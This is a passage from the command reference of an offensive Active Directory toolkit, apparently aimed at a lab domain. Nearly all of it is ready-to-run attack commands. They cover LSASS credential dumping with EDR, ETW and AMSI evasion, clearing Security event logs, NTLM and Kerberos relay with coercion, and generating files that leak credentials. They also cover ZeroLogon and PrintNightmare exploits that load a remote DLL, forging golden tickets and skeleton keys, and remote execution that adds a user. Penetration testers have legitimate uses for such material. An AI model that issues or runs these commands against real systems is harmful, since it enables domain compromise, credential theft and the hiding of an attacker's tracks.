  {"dn":"CN=john,CN=Users,DC=sevenkingdoms,DC=local","attrs":{"SIDHistory":["S-1-5-21-1234-5678"]}}
]' -d sevenkingdoms.local -u vagrant -p vagrant

# Tailor attributes with ---type (KeyCredential, SIDHistory, SPN, AdminCount)
ovt dcshadow --target-dc DC01 --domain sevenkingdoms.local --type SIDHistory --admin -d sevenkingdoms.local -u vagrant -p vagrant

# Cleanup after DCShadow operation
ovt dcshadow --target-dc DC01 --domain sevenkingdoms.local --cleanup -d sevenkingdoms.local -u vagrant -p vagrant
```

| Subcommand (implicit) | Flags | What it does |
|---|---|---|
| `dcshadow` | `--target-dc`/`-t` (required), `--domain`/`-d` (required), `--objects` (JSON string), `--type` (SIDHistory/KeyCredential/SPN/AdminCount), `--admin`, `--cleanup` | Register rogue DC and push attribute changes via MS-DRSR |

---

## Local Credential Dumpers (`ovt local-creds`)

Aliases: `localcreds`.

Execute modular credential dumping tools against a target host via SMB/WMI. Each dumper is a standalone Rust module with ETW/AMSI bypass support.

```bash
# Dump LSASS with SafetyKatz (runs procdump-style + parsing)
ovt local-creds safety-katz -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant

# Dump with NanoDump (minidump variant, smaller footprint)
ovt local-creds nanodump -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant

# Dump with HandleKatz (handle-based LSASS dump)
ovt local-creds handle-katz -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant

# Dump with Dumpert (direct system call, no Win32 API)
ovt local-creds dumpert -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant

# Dump with LaZagne (browsers, vaults, WiFi, credentials)
ovt local-creds lazagne -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant

# Run all dumpers in sequence, aggregate results
ovt local-creds all --all -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant
```

| Subcommand | Flags | What it does |
|---|---|---|
| `safety-katz` | Standard auth flags | LSASS dump via procdump-style + parsing |
| `nanodump` | Standard auth flags | Minidump variant, smaller footprint |
| `handle-katz` | Standard auth flags | Handle-based LSASS dump |
| `dumpert` | Standard auth flags | Direct system call dump, no Win32 API |
| `lazagne` | Standard auth flags | Extract browser/vault/Wi-Fi credentials |
| `all` | `--all` | Run all dumpers, aggregate results |

---

## Sherlock Vuln Enumeration (`ovt sherlock`)

Aliases: `vuln-check`, `missing-kbs`.

Windows kernel/service vulnerability enumeration via missing KB discovery. Queries patch level via WMIC/PowerShell, cross-references against known CVE database.

```bash
# Full vulnerability scan against target
ovt sherlock -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant

# Scan specific CVEs only
ovt sherlock -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant --cves CVE-2025-21333

# Output in JSON format for tooling
ovt sherlock -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant --format json

# Output CSV
ovt sherlock -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant --format csv

# Risk scoring threshold
ovt sherlock -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant --min-risk high
```

| Subcommand (implicit) | Flags | What it does |
|---|---|---|
| `sherlock` | `--cves` (comma-separated), `--format` (json/csv/text), `--min-risk` (low/medium/high/critical) | KB discovery, CVE cross-reference, risk scoring, exploit recommendations |

---

## LSASS Dump (`ovt dump-lsass`)

Evasive in-process LSASS credential dump using raw syscalls (EDR/Defender bypass).

```bash
# Auto-detect method and dump LSASS
ovt dump-lsass -d sevenkingdoms.local -u vagrant -p vagrant

# Specify output file
ovt dump-lsass -d sevenkingdoms.local -u vagrant -p vagrant -o /tmp/lsass.dmp

# Force minidump method (comsvcs.dll in-process)
ovt dump-lsass -d sevenkingdoms.local -u vagrant -p vagrant --method minidump

# Force direct method (NtReadVirtualMemory page walk)
ovt dump-lsass -d sevenkingdoms.local -u vagrant -p vagrant --method direct

# Specify LSASS PID
ovt dump-lsass -d sevenkingdoms.local -u vagrant -p vagrant --pid 672

# Skip ETW suppression
ovt dump-lsass -d sevenkingdoms.local -u vagrant -p vagrant --no-etw-suppress
```

| Flag | Default | What it does |
|---|---|---|
| `-o`, `--output` | none (memory-only) | Output file path for the minidump |
| `--method` | `auto` | `auto`, `minidump`, `direct` |
| `--pid` | auto-detected | LSASS process ID |
| `--no-etw-suppress` | `false` | Skip ETW suppression |

---

## Event Log Operations (`ovt events`)

Alias: `ovt eventlog`.

Windows event log hygiene via the MS-EVEN RPC primitives
(`ElfrClearLogFileW` / `ElfrBackupEventLogW`, over the `\pipe\eventlog`):

```bash
# Clear (truncate) the System log on a target host
ovt events clear --target 192.168.57.10 --log-name System

# Clear Security (default log is System)
ovt events clear --target 192.168.57.10 --log-name Security

# Custom target path (overrides --log-name)
ovt events clear --target 192.168.57.10 --path "C:\Windows\System32\Winevt\Logs\Security.evtx"

# Back up a log to an attacker-chosen path on the remote host (rarely blocked,
# and keeps an evidence copy for the report)
ovt events backup --target 192.168.57.10 --log-name Security `
    --path "C:\Windows\Temp\security_backup.evtx"
```

| Subcommand | Flags | What it does |
|---|---|---|
| `clear` | `--target` (required), `--log-name` (default: `System`), `--path` (optional override) | Truncate an event log as SYSTEM via MS-EVEN |
| `backup` | `--target` (required), `--log-name` (default: `System`), `--path` (required) | Copy an event log to a remote path via MS-EVEN |

---

## Credential Guard Check (`ovt cg`)

Check Credential Guard status on a target host.

```bash
# Check Credential Guard status
ovt cg --target 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant
```

---

## EDR Assessment & Evasion (`ovt edr`)

Assess and evade EDR solutions on target hosts.

```bash
# Assess EDR landscape -- detect hooked functions, EDR processes/drivers, ETW, AMSI
ovt edr assess -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant

# Apply stealth profile -- unhook NTDLL, abolish ETW, suppress AMSI
ovt edr evade -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant
```

| Subcommand | What it does |
|---|---|
| `assess` | Detect hooked functions, EDR processes/drivers, ETW, AMSI |
| `evade` | Unhook NTDLL, abolish ETW, suppress AMSI |

---

## Wi-Fi Credential Extraction (`ovt wifi`)

Alias: `wlan`.

Extract saved Wi-Fi profile credentials from a target host.

```bash
# Extract Wi-Fi profiles and saved passwords
ovt wifi -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant
```

---

## Relay & Coercion (`ovt ntlm`)

Alias: `ovt relay`.

```bash
# Generic relay to any target URI (smb/http/https/ldap/ldaps/mssql/msmq/smtp/imap)
ovt ntlm relay --targets "smb://192.168.57.10" --port 8080

# SMB relay (SMB -> SMB)
ovt ntlm smb-relay --targets "smb://192.168.57.10" --port 8445

# HTTP relay (HTTP -> HTTP, e.g., Exchange)
ovt ntlm http-relay --targets "https://mail.corp.local/ews/exchange.asmx" --port 8080

# LDAP relay with GSS-SPNEGO (host form, --port defaults to 389)
ovt ntlm ldap-relay --target 192.168.57.10 --port 389

# HTTP->SMB asymmetric relay (capture HTTP, replay to SMB)
ovt ntlm http-asymmetric --targets "http://192.168.57.10/certsrv/","smb://192.168.57.10" --port 8080

# ADCS relay: generic HTTP relay pointed at the certsrv endpoint
# (coerce the DC machine auth onto it for the ESC8 outcome)
ovt ntlm relay --targets "http://192.168.57.10/certsrv/" --port 8080 `
    --auto-coerce-targets "kingslanding.sevenkingdoms.local"

# Capture NTLM hashes (Responder-style)
ovt ntlm capture --interface eth0
ovt ntlm capture --interface eth0 --no-poison

# SMB capture daemon (rogue SMB2 server: fingerprints, NTLMv1/v2 capture)
ovt ntlm smb-daemon --interface 0.0.0.0 --port 445

# impacket smbserver.py parity: serve a local dir as an SMB share
# while still capturing credentials on every session setup
ovt ntlm smb-daemon --share-root ./payloads --share-name payloads

# krbrelayx parity: capture Kerberos AP-REQs from PKU2U/SMB3 session setups
# and write .kirbi files (usable with pass-the-ticket)
ovt ntlm smb-daemon --krb5-capture --ticket-dir ./krb_tickets

# With the krbtgt AES256/RC4 key (hex): tickets are decrypted inline and the
# resulting .krbi files carry the real session key -- directly ptt-able
ovt ntlm smb-daemon --krb5-capture --ticket-dir ./krb_tickets `
    --krb-key 64c2a0f2a8c30ba2b19be83a5d5561c7e48ba2ea45bd4856cf1e42b19d98a2c1

# krbrelayx --relay parity: forward the captured AP-REQs at a target
# (implies --krb5-capture; plain Kerberos auth, no NTLM challenge involved)
ovt ntlm smb-daemon --krb-relay "ldap://192.168.57.10:389"
ovt ntlm smb-daemon --krb-relay "ldaps://192.168.57.10:636"
ovt ntlm smb-daemon --krb-relay "http://192.168.57.10:80/certsrv/"

# Poisoner (LLMNR/NBT-NS/mDNS spoofing)
ovt ntlm poison --interface eth0

# Responder (HTTP/SMB/MySQL/FTP/LDAP rogue servers)
ovt ntlm respond --interface eth0

# Coercion -- the trigger techniques (PrinterBug MS-RPRN / PetitPotam MS-EFSRPC /
# DFSCoerce MS-DFSNM / ShadowCoerce MS-FSRVP) are built into the relay commands:
# the controller raises the listener, then fires the coercion at every host in
# --auto-coerce-targets with the UNC pointed at your listener IP.

# LDAP relay with authenticated auto-coercion (one command does listener + triggers)
ovt ntlm ldap-relay --target 192.168.57.10 --port 8080 `
    --auto-coerce-targets 192.168.57.22 --auto-coerce-domain sevenkingdoms.local `
    --auto-coerce-user vagrant --auto-coerce-password vagrant

# Generic relay to SMB with null-session (lazy) auto-coercion
ovt ntlm relay --targets "smb://192.168.57.10" --port 8080 --auto-coerce-targets 192.168.57.22

# Exchange relay via NTLM (CVE-2024-21410) -- bare host, TLS by default on 443
ovt ntlm exchange -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant `
    --target mail.corp.local --port 443

# ...or plain HTTP (add --no-tls), custom EWS path if != /EWS/Exchange.asmx
ovt ntlm exchange -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant `
    --target mail.corp.local --port 80 --no-tls --ews-path "/ews/exchange.asmx"

# SMTP relay target (ntlmrelayx parity -- SASL AUTH NTLM step conversation)
ovt ntlm relay --targets "smtp://192.168.57.22" --port 8080

# IMAP relay target (RFC 3501 AUTHENTICATE NTLM -- CAPABILITY + tagged replies)
ovt ntlm relay --targets "imap://192.168.57.22" --port 8080

# Post-auth tour: after the relay completes a session, run a command through it
# (SMB targets: exec via relayed session; MSSQL: post-auth command tour)
ovt ntlm smb-relay --targets "smb://192.168.57.10" --port 8445 `
    --command "whoami /priv"

# All relay options:
#   --socks5-proxy <PROXY>          Route through SOCKS5 proxy
#   --tls-verify                    Validate server TLS cert
#   --auto-coerce-domain/user/pass  Auto-trigger coercion before relay
#
# Target URI prefixes (default port per scheme):
#   smb://(:445) http://(:80) https://(:443) ldap://(:389) ldaps://(:636)
#   mssql://(:1433) msmq://(:1801) smtp://(:587) imap://(:143) exchange://
```

| Subcommand | Flags | What it does |
|---|---|---|
| `capture` | `--interface`/`-i` (default: `0.0.0.0`), `--port`/`-P` (default: `445`), `--no-poison` | Capture NTLM hashes |
| `smb-daemon` | `--interface`/`-i`, `--port`/`-P` (default: `445`), `--challenge` (8-byte hex), `--share-root` + `--share-name` (smbserver.py mode), `--hash-format summary\|hashcat\|john`, `--output-file`/`-o`, `--krb5-capture` + `--ticket-dir` + `--krb-key` (krbrelayx capture), `--krb-relay ldap://DC:389` (krbrelayx --relay: forward AP-REQs to LDAP/HTTP target) | Rogue SMB2 server: NTLM capture, hosted file share, Kerberos AP-REQ capture to pass-the-ticket `.kirbi` |
| `relay` | `--targets`/`-t` (required, comma-separated), `--port`/`-P` (default: `0`), `--command`/`-c` (post-auth SMB exec), `--no-poison`, `--auto-coerce-targets` + `--auto-coerce-domain/user/password` | Relay to targets |
| `smb-relay` | `--targets`/`-t` (required), `--port`/`-P` (default: `445`), `--command`/`-c`, `--auto-coerce-*` | SMB relay with signing bypass |
| `http-relay` | `--targets`/`-t` (required), `--port`/`-P` (default: `80`), `--command`/`-c`, `--auto-coerce-*` | HTTP/HTTPS relay |
| `ldap-relay` | `--target` (host, required), `--port` (default: `389`), `--ldaps`, `--no-signing-bypass`, `--auto-coerce-*` | LDAP relay |
| `http-asymmetric` | `--targets` (required, `http://`+`smb://` mix), `--port`/`-P` (default: `80`), `--interface`/`-i`, `--socks5-proxy` | HTTP capture -> SMB replay asymmetric relay |
| `tls-relay` | `--targets`/`-t` (required), `--port`/`-P` (default: `443`), `--interface`/`-i`, `--tls-cert` + `--tls-key` (required), `--mtls-client-ca`, `--cbt-mode strip\|passthrough\|validate` | TLS-wrapped relay with mTLS identity + CBT handling |
| `poison` | `--interface`/`-i` (default: `0.0.0.0`) | LLMNR/NBT-NS/mDNS spoofing |
| `respond` | `--interface`/`-i` (default: `0.0.0.0`) | Rogue protocol servers |
| `exchange` | `--target`/`-t` (host, required), `--port` (default: `443`), `--no-tls`, `--ews-path`, `--mapi-path`, `--version` (2013\|2016), TLS `--tls-client-cert/--tls-client-key/--tls-verify`, `--socks5-proxy` | Exchange (EWS) NTLM relay (CVE-2024-21410) |
| `captive-portal` | `--interface`, `--port`/`-P`, `--template` | Rogue captive portal credential harvester |
| `leak` | `--unc` (required, e.g. `\\10.0.0.1\leak`), `--output-dir`/`-o`, `--formats`/`-f`, `--bundle` | NTLM credential leak artifact generator (CVE-2025-24054/24071, CVE-2024-43451) |

> Coercion triggers (PrinterBug MS-RPRN, PetitPotam MS-EFSRPC, DFSCoerce
> MS-DFSNM, ShadowCoerce MS-FSRVP) run *inside* the relay controller via
> `--auto-coerce-targets <hosts>` (+ optional authenticated
> `--auto-coerce-domain/user/password`); there are no separate `ovt ntlm
> trigger-*` subcommands.


### NTLM Leak Generator (`ovt ntlm leak`)

Generates targeted files that force Explorer to authenticate to an attacker
share when opened/previewed (NTLM leakage, no macros needed):

```bash
# Base64 bundle of every format (paste into an HTML reporter / save manually)
ovt ntlm leak --unc \\10.0.0.1\leak --bundle

# Write all artifacts to a folder
ovt ntlm leak --unc \\10.0.0.1\leak --output-dir ./out

# Only the .library-ms (CVE-2025-24054) and .lnk formats
ovt ntlm leak --unc 10.0.0.1\leak -f library-ms -f lnk

# Shared formats for the -f flag:
#   library-ms, searchconnector-ms, url, website, scf, lnk
```

| Format | CVE | Trigger |
|---|---|---|
| `library-ms` | CVE-2025-24054 / 24071 | Explorer preview/save |
| `searchconnector-ms` | CVE-2025-24054 | Explorer preview |
| `url` | CVE-2024-43451 | Icon path resolution |
| `website` | CVE-2024-43451 | Icon path resolution |
| `scf` | (classic) | Explorer folder view refresh |
| `lnk` | best-effort (MS-SHLLINK) | Icon path resolution |

---

## ZeroLogon (`ovt zerologon`)

Netlogon empty-password auth bypass (CVE-2020-1472). `check`/`probe` are safe;
`exploit` is destructive and gated behind `--force`.

```bash
# Deterministic check -- authenticate with an EMPTY machine password
ovt zerologon check -t 192.168.57.10

# Non-destructive 1/256 probe (works even when the machine password is set)
ovt zerologon probe -t 192.168.57.10

# Full exploit (DESTRUCTIVE: machine account password -> empty)
# requires --force, then IMMEDIATELY DCSync and restore the password
ovt zerologon exploit -t 192.168.57.10 --force
ovt dump -t 192.168.57.10 source ntds -d sevenkingdoms.local \
    --user "DC01$" -w <empty-password>
# Restore: reset the DC machine password with the original NT hash
```

| Subcommand | Flags | What it does |
|---|---|---|
| `check` | `--target`/`-t` (required), `--computer-name` | Empty-password Authenticate3 (single attempt) |
| `probe` | `--target`/`-t`, `--computer-name`, `--max-attempts` (default `2000`) | 1/256 auth-bypass brute force (noisy, non-destructive) |
| `exploit` | `--target`/`-t`, `--computer-name`, `--max-attempts`, `--force` | Auth bypass + `NetrServerPasswordSet2` (empty password) |

---

## PrintNightmare (`ovt printnightmare`)

Spooler RCE via `RpcAddPrinterDriverEx` (CVE-2021-1675 / CVE-2021-34527).
Runs over `\pipe\spoolss`; works unauthenticated or with `--username/--password/--domain`.

```bash
# Classify the spooler (invalid driver -> parse status 0x57 = vulnerable)
ovt printnightmare check -t 192.168.57.22

# RCE: spooler loads an attacker UNC path as SYSTEM
# host the DLL content on a readable SMB share first
ovt printnightmare exploit -t 192.168.57.22 \
    --dll \\10.0.0.1\share\evil.dll --driver-name PN_RCE

# Enumerate installed drivers (DRIVER_INFO_2)
ovt printnightmare list -t 192.168.57.22

# Cleanup
ovt printnightmare delete -t 192.168.57.22 --driver-name PN_RCE
```

| Subcommand | Flags | What it does |
|---|---|---|
| `check` | `--target`/`-t` (required) | Status classification (`0x57` vulnerable / `0x8001011B`+ patched) |
| `exploit` | `--target`/`-t`, `--dll` (required), `--driver-name` (default `PN_RCE`) | RpcAddPrinterDriverEx opnum 89, flags `0x8014` |
| `delete` | `--target`/`-t`, `--driver-name` | RpcDeletePrinterDriverEx opnum 84 |
| `list` | `--target`/`-t` | RpcEnumPrinterDrivers opnum 10 (round 1 + round 2) |

NOTE: Print Spooler is OFF by default on stock Windows Server 2025; the tool
reports an inaccessible pipe in that case.

---

## Shadow Credentials (`ovt shadow`)

```bash
# Add KeyCredential to a target user (requires write permission on target)
ovt shadow add -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant `
    --target "vagrant" --device-id "test-device"

# Remove KeyCredential from target
ovt shadow remove -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant `
    --target "vagrant" --device-id "test-device"

# List shadow credentials on target
ovt shadow list -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant `
    --target "vagrant"

# Full attack: add key, get TGT, remove key
ovt shadow attack -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant `
    --target "vagrant"
```

---

## LAPS (`ovt laps`)

Read local admin passwords stored in AD (LAPS v1 + v2).

```bash
# Read LAPS passwords (requires LAPS permission)
ovt laps get -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant

# Read LAPS password for a specific computer
ovt laps get -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant --computer "KINGSLANDING$"

# Read LAPS v2 encrypted password
ovt laps get-v2 -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant --computer "KINGSLANDING$"
```

| Flag | Default | What it does |
|---|---|---|
| `--computer` | none | Only query a specific computer |

---

## RID Cycling (`ovt rid`)

Aliases: `ovt rid-cycle`, `ovt rid-brute`.

Enumerate users/groups via MS-SAMR.

```bash
# Default range (RID 500-10500)
ovt rid -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant

# Custom range
ovt rid -H 192.168.57.10 -d sevenkingdoms.local --start-rid 500 --end-rid 50000

# Null session (no creds needed, if DC allows it)
ovt rid -H 192.168.57.10 -d sevenkingdoms.local --null-session
```

| Flag | Default | What it does |
|---|---|---|
| `--start-rid` | `500` | Starting RID |
| `--end-rid` | `10500` | Ending RID |
| `--null-session` | `false` | Use null session (no credentials) |

---

## BloodHound Integration (`ovt bloodhound`)

```bash
# Collect BloodHound data (users, groups, computers, OUs, GPOs, trusts)
ovt bloodhound collect -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant

# Collect with detailed ACL analysis
ovt bloodhound collect -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant --include-acls

# Analyze collected data (find shortest attack paths)
ovt bloodhound analyze -d sevenkingdoms.local --input-dir ./bloodhound_data

# Run Cypher query against collected data
ovt bloodhound query -d sevenkingdoms.local --query "MATCH (n:User) RETURN n.name LIMIT 10"

# Visualize attack graph in terminal
ovt bloodhound viz -d sevenkingdoms.local --input-dir ./bloodhound_data
```

---

## Attack Graph Engine (`ovt graph`)

Build, query, and export the attack relationship graph. BloodHound vibes, zero Neo4j.

```bash
# Build the graph from enumeration data
ovt graph build -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant

# Launch interactive TUI graph viewer
ovt graph view --file attack_graph.json
ovt graph view -i ./bloodhound-json/

# Launch interactive BloodHound-style hierarchy/tree explorer
ovt graph tree --file attack_graph.json
ovt graph tree -i ./bloodhound-json/

# Launch browser-based graph GUI (local web server)
ovt graph gui --file attack_graph.json
ovt graph gui -i ./graphs/
ovt graph gui -i ./graphs/ --port 8080

# Find shortest path between two nodes (from/to are positional)
ovt graph path vagrant "Domain Admins"

# Find ALL paths to Domain Admins from a user
ovt graph path-to-da vagrant

# Graph stats (over a saved graph)
ovt graph stats --file attack_graph.json

# Export (JSON or BloodHound format)
ovt graph export --output graph.json
ovt graph export --output bloodhound.json --bloodhound
```

| Subcommand | Flags | What it does |
|---|---|---|
| `build` | `--file` (default: `attack_graph.json`) | Build graph from LDAP |
| `view` | `--input`/`-i` (default: `attack_graph.json`) | TUI graph viewer (aliases: `visual`, `ui`, `viz`) |
| `tree` | `--input`/`-i` (default: `attack_graph.json`) | Tree explorer (aliases: `hierarchy`, `explore`) |
| `gui` | `--input`/`-i`, `--port` (default: `0` = free port) | Browser-based GUI (aliases: `web`, `browser`) |
| `path` | `--from` (required), `--to`/`-t` (required) | Shortest path between two nodes |
| `path-to-da` | `--from` (required) | All paths to Domain Admins |
| `stats` | `--file` | Graph statistics |
| `export` | `--output`/`-o`, `--bloodhound`/`-B` | Export graph to JSON |

---

## Reaper Assessment (`ovt reaper`)

The "tell me everything" command. Runs all enumeration modules against the DC via LDAP. Aliases: `ovt harvest`.

```bash
# Full domain risk assessment
ovt reaper -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant

# Reaper with specific modules
ovt reaper -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant --modules "users,computers,groups,acls"

# Snaffler module (share scanning for sensitive files)
ovt reaper -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant --snaffle

# Snaffler with custom share and depth
ovt reaper -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant --snaffle --snaffle-shares "admin$,C$" --snaffle-depth 3

# ACL analysis (find abusable permissions)
ovt reaper -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant --acl

# LAPS audit (check LAPS deployment status)
ovt reaper -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant --laps

# MSSQL audit (find SQL Server instances and privilege escalations)
ovt reaper -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant --mssql

# Big domain? Increase page size
ovt reaper -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant --page-size 1000

# Export results to JSON
ovt reaper -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant --outfile ./report.json
```

| Flag | Default | What it does |
|---|---|---|
| `--modules`, `-m` | all | Comma-separated: `users`, `computers`, `groups`, `acls`, `trusts`, `gpos` |
| `--page-size` | `500` | LDAP page size |
| `--snaffle` | `false` | Enable share scanning for sensitive files |
| `--snaffle-shares` | | Custom shares to scan (comma-separated) |
| `--snaffle-depth` | `5` | Directory traversal depth |
| `--acl` | `false` | ACL analysis |
| `--laps` | `false` | LAPS audit |
| `--mssql` | `false` | MSSQL audit |

---

## Forge Ticket Forging (`ovt forge`)

Forge tickets and persist access.

```bash
# Golden Ticket (requires krbtgt hash from DCSync)
ovt forge golden -d sevenkingdoms.local --krbtgt-hash "<nt-hash>" --user "administrator" --sid "S-1-5-21-<domain-sid>"
ovt forge golden -d sevenkingdoms.local --krbtgt-hash "<nt-hash>" --user "administrator" --sid "S-1-5-21-<domain-sid>" --outfile golden.kirbi

# Silver Ticket (requires service account hash)
ovt forge silver -d sevenkingdoms.local --service-hash "<nt-hash>" --user "administrator" --spn "cifs/kingslanding.sevenkingdoms.local"
ovt forge silver -d sevenkingdoms.local --service-hash "<nt-hash>" --user "administrator" --spn "cifs/kingslanding.sevenkingdoms.local" --outfile cifs.kirbi

# Diamond Ticket (TGT modification) -- requires valid TGT
ovt forge diamond -d sevenkingdoms.local --user "vagrant" --domain-sid "S-1-5-21-<domain-sid>" --tgt ./tgt.kirbi

# Skeleton Key (patch DC LSA)
ovt forge skeleton -H 192.168.57.10 -d sevenkingdoms.local -u administrator -p 'Password123!' --payload-path ./mimilib.dll

# Convert ticket to different formats
ovt forge convert-ticket --input silver.kirbi --output silver.ccache

# Convert hash formats
ovt forge convert-hash --input <nt-hash> --format john

# Dry run (validate config without executing)
ovt forge golden -d sevenkingdoms.local --krbtgt-hash "00000000000000000000000000000000" --user "administrator" --sid "S-1-5-21-1234" --dry-run
```

| Subcommand | Required Flags | What it forges |
|---|---|---|
| `golden` | `--domain-sid`, `--krbtgt-hash`, `--user` (default: Administrator), `--rid` (default: 500), `--output` (default: golden.kirbi) | TGT signed with KRBTGT hash |
| `silver` | `--domain-sid`, `--service-hash`, `--spn`, `--user` (default: Administrator), `--rid` (default: 500), `--output` (default: silver.kirbi) | TGS for a specific service |
| `diamond` | `--domain-sid`, `--user`, `--tgt` | Modified TGT (PAC replacement) |
| `skeleton` | `--dc-host`, `--domain`, `--username`, `--payload-path` | LSA skeleton key patch |
| `convert-ticket` | `--input`, `--output` | Ticket format conversion |
| `convert-hash` | `--input`, `--format` | Hash format conversion |

---

## Move Lateral Movement (`ovt move`)

Aliases: `ovt lateral`.

```bash
# SMB file operations

# List SMB shares
ovt move smb ls -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant --share "C$"

# Upload file
ovt smb put -t 192.168.57.10 -l ./payload.exe -r "C$/Windows/Temp/payload.exe" -d sevenkingdoms.local -u vagrant -p vagrant

# Download file
ovt smb get -t 192.168.57.10 --path "C$/Windows/Temp/payload.exe" -d sevenkingdoms.local -u vagrant -p vagrant

# Remote execution

# SMBExec (service creation via SCM)
ovt exec -t 192.168.57.10 --command "whoami" -d sevenkingdoms.local -u vagrant -p vagrant --method smbexec

# WMIExec (WMI + SCM fallback)
ovt exec -t 192.168.57.10 --command "ipconfig" -d sevenkingdoms.local -u vagrant -p vagrant --method wmiexec

# PsExec style execution
ovt exec -t 192.168.57.10 --command "net user added_user Pass123! /add" -d sevenkingdoms.local -u vagrant -p vagrant --method psexec

# WinRM execution (cross-platform)
ovt exec -t 192.168.57.10 --command "whoami" -d sevenkingdoms.local -u vagrant -p vagrant --method winrm

# RID cycling (enumerate domain accounts via SAMR; top-level command + aliases rid-cycle/rid-brute)
ovt rid -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant --end-rid 5000

# Trust operations
ovt move trusts -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant

# Trust map (visualize trust relationships)
ovt move map -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant

# Escalation path analysis
ovt move escalation -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant

# MSSQL enumeration
ovt move mssql -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant

# SCCM enumeration
ovt move sccm -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant

# Crawler with responder/poisoner
ovt move crawl -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant --poison-ip 192.168.57.5 --respond
```

---

## SMB Operations (`ovt smb`)

```bash
# List shares on a target (null session / anonymous)
ovt smb shares --target 192.168.57.10

# List shares with credentials
ovt smb shares --target 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant

# Check admin access on multiple targets
ovt smb admin --targets 192.168.57.10,192.168.57.22 -d sevenkingdoms.local -u vagrant -p vagrant

# Spider shares for juicy files
ovt smb spider --target 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant
ovt smb spider --target 192.168.57.10 --extensions ".config,.xml,.txt,.sql"

# Download a file from a share
ovt smb get --target 192.168.57.10 --path "SYSVOL/sevenkingdoms.local/Policies/passwords.xml" \
  -d sevenkingdoms.local -u vagrant -p vagrant

# Upload a file to a share
ovt smb put --target 192.168.57.10 --local payload.exe --remote "C$/Windows/Temp/payload.exe" \
  -d sevenkingdoms.local -u vagrant -p vagrant

# List a directory with smbclient-style attributes, size and mtime
ovt smb ls --target 192.168.57.10 --path "SYSVOL/sevenkingdoms.local" \
  -d sevenkingdoms.local -u vagrant -p vagrant

# Create a directory / delete a file / remove a directory / rename
ovt smb mkdir --target 192.168.57.10 --path "C$/Windows/Temp/newdir" -d DOMAIN -u USER -p PASS
ovt smb rm    --target 192.168.57.10 --path "C$/Windows/Temp/payload.exe" -d DOMAIN -u USER -p PASS
ovt smb shell --target 192.168.57.10 --share SYSVOL --path sevenkingdoms.local -d DOMAIN -u USER -p PASS

# Pull a file back off a share and keep it locally
ovt smb get --target 192.168.57.10 --path "SYSVOL/sevenkingdoms.local/scripts/login.ps1" \
  -d sevenkingdoms.local -u vagrant -p vagrant

# Dump the SMB2 signing key derivation for pcap comparison
ovt smb sign-diag --target 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant
ovt smb sign-diag --target 192.168.57.10 --nt-hash <NTHASH>
```

| Subcommand | Flags | What it does |
|---|---|---|
| `shares` | `--target`/`-t` (required) | List SMB shares |
| `admin` | `--targets`/`-t` (required) | Check admin access (comma-separated) |
| `spider` | `--target`/`-t` (required), `--extensions`, `--grep`, `--regex`, `--output-dir`, `--max-depth` | Spider for sensitive files |
| `get` | `--target`/`-t` (required), `--path`/`-P` (required) | Download file from share |
| `put` | `--target`/`-t` (required), `--local`/`-l` (required), `--remote`/`-r` (required) | Upload file to share |
| `ls` | `--target`/`-t` (required), `--path` (required) | Directory listing with DOS attributes, size and mtime |
| `rm` | `--target`/`-t` (required), `--path` (required) | Delete a file |
| `mkdir` | `--target`/`-t` (required), `--path` (required) | Create a directory |
| `shell` | `--target`/`-t` (required), `--share`/`-s`, `--path`, `--commands`/`-c`, `--quiet`/`-q` | Interactive smbclient-compatible shell (opens **on the share**) |
| `sign-diag` | `--target`/`-t` (required) | Print exported session key, preauth hash and every candidate SMB2 signing key |

### `ovt smb shell` — smbclient-compatible shell

`ovt smb shell -t <host> -s <share>` opens a shell **directly on the share**, the
